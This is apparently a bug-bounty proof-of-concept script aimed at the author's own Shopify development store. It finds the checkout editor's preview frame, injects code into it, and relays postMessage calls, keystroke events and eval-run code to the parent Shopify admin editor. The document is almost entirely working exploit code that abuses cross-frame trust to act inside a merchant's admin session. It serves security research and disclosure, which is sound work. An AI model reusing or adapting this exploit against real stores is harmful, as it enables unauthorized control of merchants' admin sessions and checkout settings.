// Security test, own development store xenoids-sh4-us only (HackerOne: xenoids).
// Shows that script on the store's address can talk to the Shopify checkout editor as its preview frame.
(()=>{ self.zqlog=[];
 const box=document.createElement('pre'); box.id='zqbox'; box.style='white-space:pre-wrap;font:16px/1.5 monospace;padding:12px';
 const say=self.zqsay=x=>{ zqlog.push(x); box.textContent+=x+'\n'; };
 const b=document.createElement('button'); b.id='zqgo'; b.textContent='Open example'; b.style='font-size:22px;padding:14px';
 document.body.replaceChildren(b,box); say('script runs on '+location.origin+location.pathname);
 const find=(w,d)=>{ for(let i=0;i<w.frames.length&&d<4;i++){ const c=w.frames[i]; try{ if(c.location.hostname===location.hostname&&c.location.pathname.startsWith('/checkouts/')) return c; }catch(e){} const r=find(c,d+1); if(r) return r; } return null; };
 const IN=function(){ const wait={}; let n=0;
  addEventListener('message',e=>{ const d=e.data; if(e.source!==parent||!Array.isArray(d)||!d[1]) return; if(d[0]===1&&d[1][2]&&d[1][2].activeInspector) self.zqinit=d[1][2]; if((d[0]===1||d[0]===6)&&wait[d[1][0]]) wait[d[1][0]](d[1]); });
  const ask=(k,name,a)=>new Promise(r=>{ const id='zq'+(++n); wait[id]=r; parent.postMessage([k,[id,name,a]],'*'); setTimeout(()=>r('no answer'),8000); });
  self.zqcall=(name,...a)=>ask(0,name,a); self.zqfn=(f,a)=>ask(5,f['_@f'],a); };
 self.zqframe=()=>{ const f=self.zqwin&&find(self.zqwin,0); if(!f) return null; if(!f.zqcall&&f.document.documentElement){ const s=f.document.createElement('script'); s.textContent='('+IN+')()'; f.document.documentElement.append(s); say('code placed in the preview frame of the editor'); } return f; };
 setInterval(()=>{ try{ zqframe() }catch(e){} },60);
 self.zqkey=(key,x)=>zqframe().zqcall('userInteractionEvent',{type:'keydown',event:{key,bubbles:true,cancelable:true,...x}});
 self.zqrun=async src=>{ let o; try{ o=await (0,eval)('(async()=>{'+src+'})()'); }catch(e){ o='err '+e } document.documentElement.dataset.zq=JSON.stringify(o)||'undefined'; };
 b.onclick=()=>{ self.zqwin=open('https://admin.shopify.com/store/xenoids-sh4-us/settings/checkout/editor/profiles/'+(self.zqprofile||document.documentElement.dataset.profile||'13677560173')+'?page=checkout'); say('click: checkout editor opened in a new tab'); };
})();
